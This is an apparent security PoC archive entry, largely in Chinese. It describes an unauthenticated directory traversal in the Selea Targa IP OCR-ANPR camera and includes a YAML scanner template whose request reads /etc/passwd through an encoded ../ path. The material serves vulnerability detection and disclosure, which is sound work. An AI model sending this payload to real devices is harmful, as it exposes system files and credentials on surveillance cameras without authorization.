---
title: 'selea-targa-camera-lfi: Selea Targa IP OCR-ANPR Camera - Unauthenticated Directory Traversal'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Selea Targa IP OCR-ANPR Camera
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/selea-targa-camera-lfi.yaml
biupoc_url: https://poc.biu.life/ti/vS2FeGkdEYf7SGhL-i-ViOCnBuXJOtZgqeolsAW2OSHPx_i2gWYoSkxmEOBLb5QFY_LBuJr3FA87AcsnOIj7Eg-RgO1hzxyXUGfafawcY1hwJy2AUqH5izOk5zpQsStdQfTcqtmCjxshfw
references:
- https://www.exploit-db.com/exploits/49456
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/targa-camera-lfi.yaml
- https://www.zeroscience.mk/advisories/ZSL-2021-5616.html
- https://www.vulncheck.com/advisories/selea-targa-ip-camera-path-traversal
- https://nvd.nist.gov/vuln/detail/CVE-2025-34022
- https://securityonline.info/critical-anpr-camera-flaw-cve-2025-34022-cvss-9-3-exposes-selea-targa-devices-poc-available-no-vendor-response/
- https://exchange.xforce.ibmcloud.com/vulnerabilities/195503
- https://s4e.io/tools/selea-targa-ip-ocr-anpr-camera-lfi-detection-scanner
---

# selea-targa-camera-lfi: Selea Targa IP OCR-ANPR Camera - Unauthenticated Directory Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vS2FeGkdEYf7SGhL-i-ViOCnBuXJOtZgqeolsAW2OSHPx_i2gWYoSkxmEOBLb5QFY_LBuJr3FA87AcsnOIj7Eg-RgO1hzxyXUGfafawcY1hwJy2AUqH5izOk5zpQsStdQfTcqtmCjxshfw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Selea Targa IP OCR-ANPR Camera
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The ANPR camera suffers from an unauthenticated arbitrary file disclosure vulnerability. Input passed through the Download Archive in Storage page using get_file.php script is not properly verified before being used to download files. This can be exploited to disclose the contents of arbitrary and sensitive files via directory traversal attacks and aid the attacker to disclose clear-text credentials resulting in authentication bypass.app="Selea-ANPR-Camera"

## PoC

```yaml
id: selea-targa-camera-lfi

info:
  name: Selea Targa IP OCR-ANPR Camera - Unauthenticated Directory Traversal
  author: gy741
  severity: high
  description: |
    The ANPR camera suffers from an unauthenticated arbitrary file disclosure vulnerability. Input passed through the Download Archive in Storage page using get_file.php script is not properly verified before being used to download files. This can be exploited to disclose the contents of arbitrary and sensitive files via directory traversal attacks and aid the attacker to disclose clear-text credentials resulting in authentication bypass.
    app="Selea-ANPR-Camera"
  reference: 
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2021-5616.php

rules:
    r0:
        request:
            method: GET
            path: /CFCARD/images/SeleaCamera/%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd
        expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_selea-targa-camera-lfi-selea-targa-ip-ocr-anpr-camera-unauthenticated-directory-traversal.yaml`](../../pocs/2025/2025_selea-targa-camera-lfi-selea-targa-ip-ocr-anpr-camera-unauthenticated-directory-traversal.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/selea-targa-camera-lfi.yaml
- https://www.exploit-db.com/exploits/49456
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/targa-camera-lfi.yaml
- https://www.zeroscience.mk/advisories/ZSL-2021-5616.html
- https://www.vulncheck.com/advisories/selea-targa-ip-camera-path-traversal
- https://nvd.nist.gov/vuln/detail/CVE-2025-34022
- https://securityonline.info/critical-anpr-camera-flaw-cve-2025-34022-cvss-9-3-exposes-selea-targa-devices-poc-available-no-vendor-response/
- https://exchange.xforce.ibmcloud.com/vulnerabilities/195503
- https://s4e.io/tools/selea-targa-ip-ocr-anpr-camera-lfi-detection-scanner
